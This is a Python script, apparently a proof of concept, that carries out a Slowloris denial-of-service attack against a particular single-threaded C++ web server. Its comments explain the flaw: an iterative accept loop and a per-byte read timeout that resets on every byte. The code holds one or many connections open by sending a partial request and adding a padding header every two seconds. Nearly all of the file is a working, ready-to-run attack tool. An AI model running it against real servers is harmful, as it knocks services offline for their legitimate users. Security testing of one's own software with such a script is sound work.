#!/usr/bin/env python3
# crash_webserver.py - Slowloris denial-of-service against the provided web_server.cpp.
#
# WHY IT WORKS
# ------------
# The provided web server is single-threaded and ITERATIVE: main() accepts one
# connection, runs handle_client() to completion, and only then calls accept()
# again. handle_client() reads the request head one byte at a time:
#
#     while (head.size() < MAX_HEAD) {
#         if (!wait_readable(s, 5000)) return false;   // wait up to 5 s per byte
#         long long r = net::recv_some(s, &ch, 1);     // read ONE byte
#         ...
#         if (head ends with "\r\n\r\n") return true;  // only then is it done
#     }
#
# The 5-second timeout is reset on EVERY byte. So a client that sends one byte
# every few seconds (< 5 s) and never sends the blank line keeps handle_client()
# looping forever. Because the server is iterative, that single slow connection
# holds the one and only server thread: every other client is frozen out.
#
# ONE connection takes the whole server down. No reply is ever sent to anyone
# else. This is a permanent denial of service, not a 5-second stall.
#
# This attack is pure TCP and needs no change to run against the real Windows
# build: the vulnerable loop (iterative accept + per-byte 5 s read) is identical.
#
# usage:
#   crash_webserver.py slow  [host] [port] [seconds]   one slow connection (default)
#   crash_webserver.py flood [host] [port] [n]         n slow connections at once
import socket
import sys
import time


def one_slow_socket(host, port):
    s = socket.create_connection((host, port), timeout=5)
    # A valid start of a request, but NO terminating blank line.
    s.sendall(b"GET / HTTP/1.0\r\n")
    return s


def slow(host, port, seconds):
    print(f"[attacker] opening ONE slow connection to {host}:{port}")
    s = one_slow_socket(host, port)
    end = time.time() + seconds
    n = 0
    while time.time() < end:
        time.sleep(2)                       # < 5 s, so the server never times out
        try:
            s.sendall(b"X-Pad: pad\r\n")     # dribble one more header line
            n += 1
            print(f"[attacker] dribbled header #{n}; server still stuck in handle_client()")
        except OSError:
            print("[attacker] connection dropped")
            break
    s.close()
    print("[attacker] done")


def flood(host, port, n):
    print(f"[attacker] opening {n} slow connections to {host}:{port}")
    socks = []
    for i in range(n):
        try:
            socks.append(one_slow_socket(host, port))
        except OSError as e:
            print(f"  connection {i}: {e}")
    print(f"[attacker] holding {len(socks)} connections open; keeping them alive")
    try:
        for _ in range(30):
            time.sleep(2)
            for s in socks:
                try:
                    s.sendall(b"X-Pad: pad\r\n")
                except OSError:
                    pass
    except KeyboardInterrupt:
        pass
    for s in socks:
        s.close()


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "slow"
    host = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"
    port = int(sys.argv[3]) if len(sys.argv) > 3 else 8080
    if mode == "slow":
        seconds = int(sys.argv[4]) if len(sys.argv) > 4 else 10
        slow(host, port, seconds)
    elif mode == "flood":
        n = int(sys.argv[4]) if len(sys.argv) > 4 else 20
        flood(host, port, n)
    else:
        print(__doc__)
        sys.exit(2)
